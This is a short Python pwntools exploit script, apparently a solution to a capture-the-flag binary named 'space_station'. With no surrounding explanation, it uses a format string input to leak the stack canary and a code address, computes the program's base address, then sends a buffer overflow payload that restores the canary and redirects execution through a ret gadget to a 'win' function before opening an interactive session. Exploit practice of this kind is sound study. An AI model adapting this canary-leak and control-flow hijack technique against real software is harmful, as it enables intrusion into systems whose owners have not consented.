#!/usr/bin/env python3
from pwn import *
import re

exe = context.binary = ELF("./space_station", checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ['ptyxis', '--']

CANARY = 15
MAIN_FUNCTION = 17
OFFSET_TO_CANARY = 72
OFFSET_TO_RIP = 88

p = process(exe.path)

#gdb.attach(p)

p.recvuntil(b"ID: ")
p.sendline(f"%{CANARY}$lx.%{MAIN_FUNCTION}$lx")
raw_data = p.recvline().strip().split(b".")
canary = int(raw_data[0], 16)
main_address = int(raw_data[1], 16) - 62
exe.address = main_address - exe.sym["main"]
log.info("Canary: " + hex(canary))
log.info("Base adress: " + hex(exe.address))

ret_gadget = exe.address + 0x000000000000101a

p.recvuntil(b"\nSubmit your mission log: ")
payload = flat(
    b"A"*OFFSET_TO_CANARY,
    p64(canary),
    b"B"*8,
    p64(ret_gadget),
    p64(exe.sym["win"])
)
p.send(payload)

p.interactive()
